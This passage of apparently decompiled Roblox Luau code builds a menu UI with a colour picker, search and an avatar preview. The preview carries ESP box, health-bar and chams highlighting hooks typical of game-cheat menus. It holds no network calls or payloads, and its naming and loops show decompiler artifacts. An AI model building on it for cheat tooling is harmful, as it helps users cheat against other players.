				ZIndex = 6
			}, Frame26)

			v40(Frame27, 2)

			local v265 = v41(Frame27, t3.accent, 0, 1.6)
			local TextLabel7 = v35("TextLabel", {
				Size = UDim2.fromOffset(140, 12),
				AnchorPoint = Vector2.new(0.5, 1),
				BackgroundTransparency = 1,
				Font = Enum.Font.BuilderSansBold,
				TextSize = 10,
				TextColor3 = Color3.new(1, 1, 1),
				Visible = false,
				ZIndex = 6,
				Text = LocalPlayer.DisplayName or LocalPlayer.Name
			}, Frame26)
			local Frame28 = v35("Frame", {
				BackgroundColor3 = Color3.fromRGB(10, 8, 16),
				BackgroundTransparency = 0.25,
				Visible = false,
				BorderSizePixel = 0,
				ZIndex = 6
			}, Frame26)

			v40(Frame28, 2)

			local Frame29 = v35("Frame", {
				Size = UDim2.new(1, 0, 1, 0),
				AnchorPoint = Vector2.new(0, 1),
				Position = UDim2.new(0, 0, 1, 0),
				BackgroundColor3 = Color3.fromRGB(110, 255, 130),
				BorderSizePixel = 0,
				ZIndex = 7
			}, Frame28)

			v40(Frame29, 2)
			v257 = function(p65)
				if typeof(p65) == "Color3" then
					accent = p65
				elseif p65 then
					accent = t3.accent
				else
					accent = nil
				end

				local visible = accent ~= nil

				Frame27.Visible = visible
				TextLabel7.Visible = visible
				Frame28.Visible = visible

				if visible then
					v265.Color = accent
				end
			end

			local function v270()
				local Character = LocalPlayer.Character

				if not Character then
					return 1
				end

				local Humanoid = Character:FindFirstChildOfClass("Humanoid")

				if Humanoid and Humanoid.MaxHealth > 0 then
					return math.clamp(Humanoid.Health / Humanoid.MaxHealth, 0, 1)
				end

				local attribute = Character:GetAttribute("Health")
				local attribute2 = Character:GetAttribute("MaxHealth")

				if type(attribute) == "number" and type(attribute2) == "number" and attribute2 > 0 then
					return math.clamp(attribute / attribute2, 0, 1)
				end

				return 1
			end
			local function v275()
				if not accent or not u251 then
					return
				end

				local AbsoluteSize = ViewportFrame.AbsoluteSize

				if not (AbsoluteSize.X < 4) then
					if not (AbsoluteSize.Y < 4) then
						local v277 = AbsoluteSize.Y / 2 / math.tan(math.rad(Camera.FieldOfView / 2))
						local CFrame_ = Camera.CFrame
						local u279
						local u280
						local u281
						local u282

						local function v283(p66)
							local v284 = CFrame_:PointToObjectSpace(p66.CFrame.Position)

							if v284.Z >= -0.1 then
								return
							end

							local v285 = AbsoluteSize.X / 2 + v284.X / -v284.Z * v277
							local v286 = AbsoluteSize.Y / 2 - v284.Y / -v284.Z * v277

							if u279 then
								if v285 < u279 then
									u279 = v285
								elseif u281 < v285 then
									u281 = v285
								end

								if v286 < u280 then
									u280 = v286
								elseif u282 < v286 then
									u282 = v286
								end
							else
								u279 = v285
								u281 = v285
								u280 = v286
								u282 = v286
							end
						end

						if u254 and #u254 > 0 then
							for _, v in ipairs(u254) do
								if v.dst.Parent then
									v283(v.dst)
								end
							end
						else
							for _, descendant in ipairs(u251:GetDescendants()) do
								if descendant:IsA("BasePart") then
									v283(descendant)
								end
							end
						end

						if not u279 then
							return
						end

						local v291 = ViewportFrame.AbsolutePosition - Frame26.AbsolutePosition

						u279 -= 5
						u281 += 5
						u280 -= 6
						u282 += 4
						Frame27.Position = UDim2.fromOffset(math.floor(v291.X + u279), math.floor(v291.Y + u280))
						Frame27.Size = UDim2.fromOffset(math.floor(u281 - u279), math.floor(u282 - u280))
						TextLabel7.Position = UDim2.fromOffset(math.floor(v291.X + (u279 + u281) / 2), math.floor(v291.Y + u280 - 3))

						local v292 = v270()

						Frame28.Position = UDim2.fromOffset(math.floor(v291.X + u279 - 7), math.floor(v291.Y + u280))
						Frame28.Size = UDim2.fromOffset(3, math.floor(u282 - u280))
						Frame29.Size = UDim2.new(1, 0, v292, 0)
						Frame29.BackgroundColor3 = Color3.fromRGB(255, 70, 70):Lerp(Color3.fromRGB(110, 255, 130), v292)

						return
					end
				end
			end

			v259 = function()
				if not u251 then
					return
				end

				for _, descendant in ipairs(u251:GetDescendants()) do
					if descendant:IsA("BasePart") then
						if u252 then
							if t17[descendant] == nil then
								t17[descendant] = descendant.Color
							end

							descendant.Color = u252
							descendant.Material = Enum.Material.Neon
						elseif t17[descendant] ~= nil then
							descendant.Color = t17[descendant]
							descendant.Material = Enum.Material.Plastic
						end
					end
				end
			end

			local function v295(p67)
				return p67 ~= nil and p67.Parent ~= nil and p67:FindFirstChildWhichIsA("Humanoid") ~= nil and p67:FindFirstChild("HumanoidRootPart") ~= nil
			end
			local function v296(p68)
				if not v295(p68) then
					return
				end

				pcall(function()
					p68.Archivable = true
				end)

				local ok, result = pcall(function()
					return nil -- preview desligado (perf)
				end)

				if not ok or not result then
					return
				end

				local t18 = {
					MeshPart = true,
					Part = true,
					UnionOperation = true,
					WedgePart = true,
					TrussPart = true,
					CornerWedgePart = true,
					SpecialMesh = true,
					BlockMesh = true,
					CylinderMesh = true,
					Decal = true,
					Texture = true,
					SurfaceAppearance = true,
					Humanoid = true,
					Accessory = true,
					Accoutrement = true,
					Shirt = true,
					Pants = true,
					ShirtGraphic = true,
					BodyColors = true,
					CharacterMesh = true,
					Folder = true,
					Model = true,
					Tool = true
				}
				local n6 = 0

				for _, descendant in ipairs(result:GetDescendants()) do
					if t18[descendant.ClassName] then
						if descendant:IsA("BasePart") then
							descendant.Anchored = true
							descendant.CastShadow = false
						end
					else
						n6 += 1
						pcall(function()
							descendant:Destroy()
						end)
					end
				end

				local v303 = #result:GetDescendants()

				if v303 > 320 then
					pcall(function()
						result:Destroy()
					end)

					return
				end

				_G.__TSUO_UI_PREVIEW_INFO = {
					podados = n6,
					restam = v303
				}

				local HumanoidRootPart = result:FindFirstChild("HumanoidRootPart") or result:FindFirstChildWhichIsA("BasePart")

				if HumanoidRootPart then
					result.PrimaryPart = HumanoidRootPart
				end

				for _, child in ipairs(ViewportFrame:GetChildren()) do
					if child:IsA("Model") then
						pcall(function()
							child:Destroy()
						end)
					end
				end

				u254 = nil
				u255 = nil
				t17 = {}
				result.Parent = ViewportFrame

				if result.PrimaryPart then
					pcall(function()
						result:PivotTo(CFrame.new(0, 0, 0))
					end)

					local t19 = {
						Head = true,
						UpperTorso = true,
						LowerTorso = true,
						Torso = true,
						HumanoidRootPart = true,
						LeftUpperArm = true,
						RightUpperArm = true,
						LeftUpperLeg = true,
						RightUpperLeg = true,
						["Left Arm"] = true,
						["Right Arm"] = true,
						["Left Leg"] = true,
						["Right Leg"] = true
					}
					local vector3
					local vector32

					for _, descendant in ipairs(result:GetDescendants()) do
						if descendant:IsA("BasePart") and t19[descendant.Name] then
							local v312 = descendant.Position - descendant.Size / 2
							local v313 = descendant.Position + descendant.Size / 2

							vector3 = vector3 and Vector3.new(math.min(vector3.X, v312.X), math.min(vector3.Y, v312.Y), math.min(vector3.Z, v312.Z)) or v312
							vector32 = vector32 and Vector3.new(math.max(vector32.X, v313.X), math.max(vector32.Y, v313.Y), math.max(vector32.Z, v313.Z)) or v313
						end
					end

					local _, v315 = result:GetBoundingBox()

					if vector3 and vector32 then
						local v316 = vector32 - vector3

						if v316.Y > 1 and v316.Y < v315.Y * 1.2 then
							v315 = v316
						end
					end

					local AbsoluteSize = ViewportFrame.AbsoluteSize
					local v318 = math.max(v315.Y, v315.X * 0.55)
					local v319

					if AbsoluteSize.Y > 4 then
						v319 = v318 * (AbsoluteSize.Y / 2 / math.tan(math.rad(Camera.FieldOfView / 2))) / ((tonumber(_G.__TSUO_PreviewFrac) or 0.6) * AbsoluteSize.Y)
					else
						v319 = v318 * 1.85 + 2
					end

					Camera.CFrame = CFrame.new(Vector3.new(0, v315.Y * 0.05, v319), Vector3.new(0, 0, 0))
				end

				u251 = result

				local HumanoidRootPart2 = p68:FindFirstChild("HumanoidRootPart") or p68:FindFirstChildWhichIsA("BasePart")
				local t20 = {}

				for _, descendant in ipairs(p68:GetDescendants()) do
					if descendant:IsA("BasePart") then
						t20[descendant.Name .. "|" .. (descendant.Parent and descendant.Parent.Name or "")] = descendant
					end
				end

				local t21 = {}

				for _, descendant in ipairs(result:GetDescendants()) do
					if descendant:IsA("BasePart") then
						local v327 = t20[descendant.Name .. "|" .. (descendant.Parent and descendant.Parent.Name or "")]

						if v327 then
							table.insert(t21, {
								dst = descendant,
								src = v327
							})
						end
					end
				end

				u254 = t21
				u255 = HumanoidRootPart2
				v259()

				if u256 then
					pcall(u256, result)
				end
			end

			local u328 = false
			local v329
			local v330
			local u331

			local function v332()
				if u328 then
					return
				end

				u328 = true
				task.delay(0.35, function()
					u328 = false
					v329(LocalPlayer.Character)

					if v330 then
						u331 = v330(LocalPlayer.Character)
					end
				end)
			end

			v258 = v332
			v329 = function(p69)
				if p69 then
					task.spawn(function()
						local v333 = tick() + 10

						while not v295(p69) do
							if tick() < v333 then
								task.wait(0.1)

								continue
							end

							break
						end

						if v295(p69) and LocalPlayer.Character == p69 then
							v296(p69)
						end
					end)

					return
				end
			end

			local t22 = {}

			local function v335(p70)
				for _, v in ipairs(t22) do
					pcall(function()
						v:Disconnect()
					end)
				end

				t22 = {}

				if not p70 then
					return
				end

				table.insert(t22, p70.ChildAdded:Connect(v332))
				table.insert(t22, p70.ChildRemoved:Connect(v332))
			end

			v329(LocalPlayer.Character)
			v335(LocalPlayer.Character)
			table.insert(t8, LocalPlayer.CharacterAdded:Connect(function(character)
				v335(character)
				v329(character)
			end))
			v330 = function(p71)
				if not p71 then
					return ""
				end

				local n7 = 0
				local t23 = {}

				for _, child in ipairs(p71:GetChildren()) do
					n7 += 1

					if not (child:IsA("Accessory") or child:IsA("Tool") or child:IsA("Shirt") or child:IsA("Pants")) then
						if not (child:IsA("CharacterMesh") or child:IsA("BasePart")) then
							continue
						end
					end

					t23[#t23 + 1] = child.Name
				end

				table.sort(t23)

				return n7 .. "|" .. table.concat(t23, ",")
			end
			u331 = v330(LocalPlayer.Character)

			local n8 = 0
			local n9 = 0
			local n10 = 0
			local n11 = 0.033333333333333333
			local u346
			local cFrame

			local function v348()
				for i, i in ipairs(u254) do
					if i.src.Parent then
						i.dst.CFrame = cFrame * (u346 * i.src.CFrame)
					end
				end
			end

			table.insert(t8, RunService.RenderStepped:Connect(function(i)
				if Frame and not Frame.Visible then
					return
				end

				n10 += i

				if n10 < n11 then
					return
				end

				i = n10
				n10 = 0
				n9 += i

				if n9 >= 6 then
					n9 = 0

					local h = v330(LocalPlayer.Character)

					if h ~= u331 then
						u331 = h
						v332()
					end
				end

				if not u251 then
					return
				end

				n8 = (n8 + i * math.rad(60)) % (math.pi * 2)
				cFrame = CFrame.Angles(0, n8, 0)

				local i = u255

				if i and i.Parent and u254 and #u254 > 0 then
					u346 = i.CFrame:Inverse()

					if not pcall(v348) then
						v332()
					end
				elseif u251.PrimaryPart then
					pcall(u251.PivotTo, u251, cFrame)
				end

				if v275 then
					pcall(v275)
				end
			end))
			table.insert(t8, {
				Disconnect = function()
					local v353, v354, v355 = ipairs(t22)
					local v356 = geniter(v353, v354, v355)
					local v357 = table.pack(v356())

					if v357[1] then
						local v358 = v357[3]

						while true do
							pcall(function()
								v358:Disconnect()
							end)

							local v359 = table.pack(v356())

							if v359[1] then
								v358 = v359[3]
							else
								break
							end
						end
					end
				end
			})
		end

		Frame19 = v35("Frame", {
			Size = UDim2.new(1, -62 - v105, 1, 0),
			Position = UDim2.fromOffset(62, 0),
			BackgroundTransparency = 1,
			ClipsDescendants = true,
			ZIndex = 1
		}, Frame23)
		Frame20 = v35("Frame", {
			Size = UDim2.new(1, 0, 1, 0),
			Position = UDim2.new(0, 0, 0, 0),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ZIndex = 1
		}, Frame19)
		Frame21 = v35("Frame", {
			Size = UDim2.new(1, 0, 1, 0),
			BackgroundTransparency = 1,
			Visible = false,
			ZIndex = 100
		}, Frame2)

		local TextButton4 = v35("TextButton", {
			Size = UDim2.new(1, 0, 1, 0),
			BackgroundColor3 = Color3.new(0, 0, 0),
			BackgroundTransparency = 1,
			Text = "",
			AutoButtonColor = false,
			ZIndex = 100,
			BorderSizePixel = 0
		}, Frame21)

		v40(TextButton4, 16)

		local Frame26 = v35("Frame", {
			Size = UDim2.fromOffset(220, 100),
			BackgroundTransparency = 1,
			ZIndex = 101
		}, Frame21)

		v35("ImageLabel", {
			Image = "rbxassetid://6015897843",
			ScaleType = Enum.ScaleType.Slice,
			SliceCenter = Rect.new(49, 49, 450, 450),
			ImageColor3 = Color3.new(0, 0, 0),
			ImageTransparency = 0.5,
			BackgroundTransparency = 1,
			Size = UDim2.new(1, 40, 1, 40),
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.new(0.5, 0, 0.5, 5),
			ZIndex = 101
		}, Frame26)

		local Frame27 = v35("Frame", {
			Size = UDim2.new(1, 0, 1, 0),
			BackgroundColor3 = t3.panel2,
			BorderSizePixel = 0,
			ZIndex = 102,
			ClipsDescendants = true
		}, Frame26)

		v40(Frame27, 12)

		local v363 = v41(Frame27, t3.accent, t3.bAccent, 1)
		local UIScale2 = v35("UIScale", {
			Scale = 1
		}, Frame26)

		v241 = function()
			v47(TextButton4, 0.2, {
				BackgroundTransparency = 1
			})
			v47(UIScale2, 0.15, {
				Scale = 0.92
			})
			task.delay(0.15, function()
				Frame21.Visible = false

				for _, child in ipairs(Frame27:GetChildren()) do
					if not (child:IsA("UICorner") or child:IsA("UIStroke")) then
						child:Destroy()
					end
				end
			end)
		end
		table.insert(t8, TextButton4.MouseButton1Click:Connect(v241))
		v242 = function(p72, p73, p74)
			for _, child in ipairs(Frame27:GetChildren()) do
				if not (child:IsA("UICorner") or child:IsA("UIStroke")) then
					child:Destroy()
				end
			end

			local Scale = UIScale.Scale

			if Scale < 0.01 then
				Scale = 1
			end

			local v370 = (p72.AbsolutePosition - Frame2.AbsolutePosition) / Scale
			local v371 = p72.AbsoluteSize / Scale
			local v372 = math.clamp(v370.X + v371.X - p73, 10, v103 - p73 - 10)
			local v373 = v370.Y + v371.Y + 8

			if v104 - 10 < v373 + p74 then
				v373 = math.max(10, v370.Y - p74 - 8)
			end

			Frame26.Size = UDim2.fromOffset(p73, p74)
			Frame26.Position = UDim2.fromOffset(v372, v373)
			Frame21.Visible = true
			TextButton4.BackgroundTransparency = 1
			v47(TextButton4, 0.25, {
				BackgroundTransparency = 0.55
			})
			UIScale2.Scale = 0.9
			v47(UIScale2, 0.24, {
				Scale = 1
			}, Enum.EasingStyle.Back)

			return Frame27
		end
		v243 = function(p75, p76, p77)
			local v374 = v242(p75, 248, 262)

			v42(v374, 13, 13, 13, 13)

			local TextButton5 = v35("TextButton", {
				Size = UDim2.new(1, 0, 0, 128),
				BackgroundColor3 = Color3.fromHSV(p76.h, 1, 1),
				AutoButtonColor = false,
				Text = "",
				BorderSizePixel = 0,
				ZIndex = 102
			}, v374)

			v40(TextButton5, 9)

			local Frame28 = v35("Frame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundColor3 = Color3.new(1, 1, 1),
				BorderSizePixel = 0,
				ZIndex = 103
			}, TextButton5)

			v40(Frame28, 9)
			v35("UIGradient", {
				Transparency = NumberSequence.new(0, 1)
			}, Frame28)

			local Frame29 = v35("Frame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundColor3 = Color3.new(0, 0, 0),
				BorderSizePixel = 0,
				ZIndex = 104
			}, TextButton5)

			v40(Frame29, 9)
			v35("UIGradient", {
				Rotation = 90,
				Transparency = NumberSequence.new(1, 0)
			}, Frame29)

			local Frame30 = v35("Frame", {
				Size = UDim2.fromOffset(13, 13),
				AnchorPoint = Vector2.new(0.5, 0.5),
				BackgroundTransparency = 1,
				ZIndex = 105
			}, TextButton5)

			v41(Frame30, Color3.new(1, 1, 1), 0, 2.2)
			v40(Frame30, 7)

			local TextButton6 = v35("TextButton", {
				Size = UDim2.new(1, 0, 0, 15),
				Position = UDim2.fromOffset(0, 137),
				BackgroundColor3 = Color3.new(1, 1, 1),
				AutoButtonColor = false,
				Text = "",
				BorderSizePixel = 0,
				ZIndex = 102
			}, v374)

			v40(TextButton6, 7)
			v35("UIGradient", {
				Color = ColorSequence.new({
					ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 0, 0)),
					ColorSequenceKeypoint.new(0.17, Color3.fromRGB(255, 255, 0)),
					ColorSequenceKeypoint.new(0.33, Color3.fromRGB(0, 255, 0)),
					ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 255, 255)),
					ColorSequenceKeypoint.new(0.67, Color3.fromRGB(0, 0, 255)),
					ColorSequenceKeypoint.new(0.83, Color3.fromRGB(255, 0, 255)),
					ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 0, 0))
				})
			}, TextButton6)

			local Frame31 = v35("Frame", {
				Size = UDim2.fromOffset(7, 21),
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(p76.h, 0, 0.5, 0),
				BackgroundColor3 = Color3.new(1, 1, 1),
				BorderSizePixel = 0,
				ZIndex = 103
			}, TextButton6)

			v40(Frame31, 3)
			v41(Frame31, t3.pvBot, 0.2, 1.2)

			local Frame32 = v35("Frame", {
				Size = UDim2.new(1, 0, 0, 22),
				Position = UDim2.fromOffset(0, 160),
				BackgroundTransparency = 1,
				ZIndex = 102
			}, v374)
			local Frame33 = v35("Frame", {
				Size = UDim2.fromOffset(22, 22),
				BackgroundColor3 = p76.cur,
				BorderSizePixel = 0,
				ZIndex = 102
			}, Frame32)

			v40(Frame33, 6)
			v41(Frame33, Color3.new(1, 1, 1), 0.7, 1.2)

			local TextBox2 = v35("TextBox", {
				Size = UDim2.new(1, -32, 1, 0),
				Position = UDim2.fromOffset(30, 0),
				BackgroundTransparency = 1,
				Font = Enum.Font.BuilderSansBold,
				TextSize = 12,
				TextColor3 = t3.dim,
				TextXAlignment = Enum.TextXAlignment.Left,
				Text = "",
				ClearTextOnFocus = false,
				ZIndex = 102
			}, Frame32)
			local t24 = {
				Color3.fromRGB(190, 70, 255),
				Color3.fromRGB(255, 77, 109),
				Color3.fromRGB(64, 224, 208),
				Color3.fromRGB(255, 210, 63),
				Color3.fromRGB(110, 255, 130),
				Color3.fromRGB(80, 160, 255),
				Color3.fromRGB(255, 140, 60),
				Color3.fromRGB(255, 255, 255)
			}
			local Frame34 = v35("Frame", {
				Size = UDim2.new(1, 0, 0, 22),
				Position = UDim2.fromOffset(0, 192),
				BackgroundTransparency = 1,
				ZIndex = 102
			}, v374)

			v35("UIListLayout", {
				FillDirection = Enum.FillDirection.Horizontal,
				Padding = UDim.new(0, 7)
			}, Frame34)

			local t25 = {}

			local function v387()
				TextButton5.BackgroundColor3 = Color3.fromHSV(p76.h, 1, 1)
				Frame30.Position = UDim2.new(p76.s, 0, 1 - p76.v, 0)
				Frame31.Position = UDim2.new(p76.h, 0, 0.5, 0)
				Frame33.BackgroundColor3 = p76.cur

				if not TextBox2:IsFocused() then
					TextBox2.Text = string.format("#%02X%02X%02X", math.floor(p76.cur.R * 255 + 0.5), math.floor(p76.cur.G * 255 + 0.5), math.floor(p76.cur.B * 255 + 0.5))
				end

				for _, v in ipairs(t25) do
					local UIStroke2 = v:FindFirstChildOfClass("UIStroke")

					if UIStroke2 then
						UIStroke2.Transparency = v.BackgroundColor3 == p76.cur and 0 or 1
					end
				end
			end

			for _, v in ipairs(t24) do
				local TextButton7 = v35("TextButton", {
					Size = UDim2.fromOffset(20, 20),
					BackgroundColor3 = v,
					AutoButtonColor = false,
					Text = "",
					BorderSizePixel = 0,
					ZIndex = 102
				}, Frame34)

				v40(TextButton7, 6)
				v41(TextButton7, Color3.new(1, 1, 1), 1, 2)
				v58(TextButton7, 0.82)
				table.insert(t25, TextButton7)
				TextButton7.MouseButton1Click:Connect(function()
					p77(v:ToHSV())
					v387()
				end)
			end

			v387()
			TextBox2.FocusLost:Connect(function()
				local v394 = TextBox2.Text:gsub("#", ""):gsub("%s", "")

				if #v394 == 6 and v394:match("^%x%x%x%x%x%x$") then
					p77(Color3.new(tonumber(v394:sub(1, 2), 16) / 255, tonumber(v394:sub(3, 4), 16) / 255, tonumber(v394:sub(5, 6), 16) / 255):ToHSV())
				end

				v387()
			end)

			local u395 = false
			local u396 = false

			local function v397(p78)
				local v398 = Vector2.new(p78.Position.X, p78.Position.Y) - TextButton5.AbsolutePosition

				p77(p76.h, math.clamp(v398.X / math.max(TextButton5.AbsoluteSize.X, 1), 0, 1), 1 - math.clamp(v398.Y / math.max(TextButton5.AbsoluteSize.Y, 1), 0, 1))
				v387()
			end
			local function v399(p79)
				local v400 = math.clamp((p79.Position.X - TextButton6.AbsolutePosition.X) / math.max(TextButton6.AbsoluteSize.X, 1), 0, 1)

				p77(v400 >= 1 and 0.9999 or v400, p76.s, p76.v)
				v387()
			end

			TextButton5.InputBegan:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					u395 = true

					if input.UserInputType == Enum.UserInputType.Touch then
						v15(TextButton5, true)
					end

					v397(input)
				end
			end)
			TextButton6.InputBegan:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					u396 = true

					if input.UserInputType == Enum.UserInputType.Touch then
						v15(TextButton6, true)
					end

					v399(input)
				end
			end)

			local connection = UserInputService.InputChanged:Connect(function(input)
				if input.UserInputType ~= Enum.UserInputType.MouseMovement then
					if input.UserInputType ~= Enum.UserInputType.Touch then
						return
					end
				end

				if u395 then
					v397(input)
				elseif u396 then
					v399(input)
				end
			end)
			local connection2 = UserInputService.InputEnded:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					if u395 then
						v15(TextButton5, false)
					end

					if u396 then
						v15(TextButton6, false)
					end

					u395 = false
					u396 = false
				end
			end)

			TextButton5.Destroying:Connect(function()
				connection:Disconnect()
				connection2:Disconnect()
			end)
		end
		Frame22 = v35("Frame", {
			Size = UDim2.new(1, 0, 1, 0),
			BackgroundTransparency = 1,
			ZIndex = 15
		}, ScreenGui)
		obj = setmetatable({}, t7)
		obj._sg = ScreenGui
		obj._tabs = {}
		obj._activeTab = nil
		obj.Options = {}
		v109(function()
			UIGradient2.Color = ColorSequence.new(t3.accent, t3.accent2)
			UIGradient.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, t3.panelTop),
				ColorSequenceKeypoint.new(v119, t3.panel),
				ColorSequenceKeypoint.new(1, t3.panel)
			})
			Frame5.BackgroundColor3 = t3.accent
			v363.Color = t3.accent
			Frame27.BackgroundColor3 = t3.panel2
			TextLabel6.TextColor3 = t3.txt
			UIStroke.Color = t3.panel
			Frame6.BackgroundColor3 = t3.accent2
			UIGradient3.Color = ColorSequence.new(t3.accent, t3.accent2)
		end)
		obj.SetPreviewChams = function(p80, p81)
			local v403 = typeof(p81) == "Color3" and p81

			u252 = v403 or nil
			obj._chamsCol = u252

			if v259 then
				v259()
			end
		end
		obj.SetPreviewESP = function(p82, p83)
			obj._espCol = typeof(p83) == "Color3" and p83 or p83 and t3.accent or nil

			if v257 then
				v257(p83)
			end
		end
		obj.SetPreviewModifier = function(p84, p85)
			u256 = type(p85) == "function" and p85 or nil

			if v258 then
				v258()
			end
		end
	end

	local u404, v405

	do
		local Frame23
		local u407
		local TextLabel6

		local function v409()
			if Frame23 then
				return
			end

			Frame23 = v35("Frame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundTransparency = 1,
				Visible = false,
				ZIndex = 38
			}, Frame19)

			local ScrollingFrame2 = v35("ScrollingFrame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
				ScrollBarThickness = 3,
				ScrollBarImageColor3 = t3.accent,
				ScrollBarImageTransparency = 0.4,
				CanvasSize = UDim2.new(),
				AutomaticCanvasSize = Enum.AutomaticSize.Y,
				ScrollingDirection = Enum.ScrollingDirection.Y,
				ZIndex = 38
			}, Frame23)

			v35("UIListLayout", {
				Padding = UDim.new(0, 6),
				SortOrder = Enum.SortOrder.LayoutOrder
			}, ScrollingFrame2)
			v42(ScrollingFrame2, 12, 12, 12, 12)
			u407 = ScrollingFrame2
			TextLabel6 = v35("TextLabel", {
				Size = UDim2.new(1, 0, 0, 40),
				BackgroundTransparency = 1,
				Font = Enum.Font.BuilderSansMedium,
				TextSize = 13,
				TextColor3 = t3.dim,
				Text = "No results",
				Visible = false,
				ZIndex = 39
			}, Frame23)
		end
		local function v411()
			local v412 = string.lower(TextBox.Text)

			if v412 == "" then
				if Frame23 then
					Frame23.Visible = false
				end

				Frame20.Visible = true

				for _, tab in ipairs(obj._tabs) do
					for _, item in ipairs(tab._items) do
						item.frame.Visible = true
					end
				end

				return
			end

			v409()

			for _, child in ipairs(u407:GetChildren()) do
				if not (child:IsA("UIListLayout") or child:IsA("UIPadding")) then
					child:Destroy()
				end
			end

			local n12 = 0

			for _, tab in ipairs(obj._tabs) do
				for _, item in ipairs(tab._items) do
					if string.find(string.lower(item.text), v412, 1, true) then
						n12 += 1

						local TextButton4 = v35("TextButton", {
							Size = UDim2.new(1, 0, 0, 40),
							BackgroundColor3 = t3.row,
							BackgroundTransparency = t3.cardTr,
							AutoButtonColor = false,
							Text = "",
							BorderSizePixel = 0,
							LayoutOrder = n12,
							ZIndex = 39
						}, u407)

						v40(TextButton4, 11)

						local v425 = v41(TextButton4, t3.line, 1, 1)

						v35("TextLabel", {
							Size = UDim2.new(1, -120, 1, 0),
							Position = UDim2.fromOffset(13, 0),
							BackgroundTransparency = 1,
							Font = Enum.Font.BuilderSansBold,
							TextSize = 14,
							TextColor3 = t3.txt,
							TextXAlignment = Enum.TextXAlignment.Left,
							TextTruncate = Enum.TextTruncate.AtEnd,
							Text = item.text,
							ZIndex = 40
						}, TextButton4)

						local TextLabel7 = v35("TextLabel", {
							Size = UDim2.fromOffset(100, 22),
							AnchorPoint = Vector2.new(1, 0.5),
							Position = UDim2.new(1, -10, 0.5, 0),
							BackgroundColor3 = t3.accent2,
							BackgroundTransparency = 0.5,
							Font = Enum.Font.BuilderSansBold,
							TextSize = 11,
							TextColor3 = t3.lav,
							TextXAlignment = Enum.TextXAlignment.Center,
							TextTruncate = Enum.TextTruncate.AtEnd,
							Text = tab._title or "Tab",
							BorderSizePixel = 0,
							ZIndex = 40
						}, TextButton4)

						v40(TextLabel7, 7)
						v41(TextLabel7, t3.accent, 0.6, 1)

						local v427 = tab

						table.insert(t8, TextButton4.MouseEnter:Connect(function()
							v47(TextButton4, 0.12, {
								BackgroundTransparency = 0.02
							})
							v47(v425, 0.12, {
								Transparency = 0.4,
								Color = t3.accent
							})
						end))
						table.insert(t8, TextButton4.MouseLeave:Connect(function()
							v47(TextButton4, 0.15, {
								BackgroundTransparency = t3.cardTr
							})
							v47(v425, 0.15, {
								Transparency = 1,
								Color = t3.line
							})
						end))
						table.insert(t8, TextButton4.MouseButton1Click:Connect(function()
							TextBox.Text = ""

							if Frame23 then
								Frame23.Visible = false
							end

							Frame20.Visible = true

							if v427.Select then
								v427.Select()
							end
						end))
					end
				end
			end

			TextLabel6.Visible = n12 == 0
			Frame20.Visible = false
			Frame23.Visible = true
		end

		table.insert(t8, TextBox:GetPropertyChangedSignal("Text"):Connect(v411))
		u404 = false

		local TextButton4 = v35("TextButton", {
			Size = UDim2.fromOffset(58, 58),
			Position = UDim2.fromOffset(12, 12),
			BackgroundColor3 = Color3.fromRGB(10, 6, 18),
			BorderSizePixel = 0,
			Text = "",
			Visible = false,
			ZIndex = 10
		}, ScreenGui)

		v40(TextButton4, 29)

		local v429 = v41(TextButton4, t3.accent, 0, 2.5)

		v40(v35("TextLabel", {
                        Size = UDim2.new(1, 0, 1, 0),
                        BackgroundTransparency = 1,
                        Text = "S",
                        Font = Enum.Font.BuilderSansExtraBold,
                        TextSize = 26,
                        TextColor3 = t3.accent,
                        TextXAlignment = Enum.TextXAlignment.Center,
                        TextYAlignment = Enum.TextYAlignment.Center,
                        ZIndex = 11
                }, TextButton4), 0)
		v109(function()
			v429.Color = t3.accent
		end)

		local v430 = v84(TextButton4, TextButton4, t8, true)

		v405 = function(p86)
			u404 = p86
			Frame22.Visible = not p86

			if p86 then
				v241()
				v47(UIScale, 0.22, {
					Scale = 0
				}, Enum.EasingStyle.Quart, Enum.EasingDirection.In)
				task.delay(0.2, function()
					if u404 then
						Frame.Visible = false
					end
				end)
				TextButton4.Visible = true
			else
				Frame.Visible = true
				v47(UIScale, 0.28, {
					Scale = u115
				}, Enum.EasingStyle.Quart)
				TextButton4.Visible = false
			end
		end
		table.insert(t8, TextButton3.MouseButton1Click:Connect(function()
			v405(true)
		end))
		table.insert(t8, TextButton4.MouseButton1Click:Connect(function()
			if v430() then
				return
			end

			v405(false)
		end))
		v84(Frame4, Frame, t8, true, function()
			return u116
		end)

		local ToggleKey = v98.ToggleKey or Enum.KeyCode.RightShift

		table.insert(t8, UserInputService.InputBegan:Connect(function(input)
			if v19() then
				return
			end

			if input.KeyCode == ToggleKey then
				v405(not u404)
			end
		end))

		if v14 then
			v405(true)
		end

		local t26 = {
			Color3.fromRGB(150, 90, 255),
			Color3.fromRGB(80, 140, 255),
			Color3.fromRGB(255, 70, 90),
			Color3.fromRGB(60, 200, 140),
			Color3.fromRGB(0, 200, 220),
			Color3.fromRGB(255, 140, 60)
		}

		local function v433(p87, p88, p89, p90)
			local Frame24 = v35("Frame", {
				Size = UDim2.new(1, 0, 0, 14),
				BackgroundTransparency = 1,
				LayoutOrder = p90,
				ZIndex = 104
			}, p89)
			local ImageLabel = v35("ImageLabel", {
				Size = UDim2.fromOffset(12, 12),
				Position = UDim2.fromOffset(0, 1),
				BackgroundTransparency = 1,
				Image = t1[p87] or t1.settings,
				ImageColor3 = t3.accent,
				ZIndex = 105
			}, Frame24)

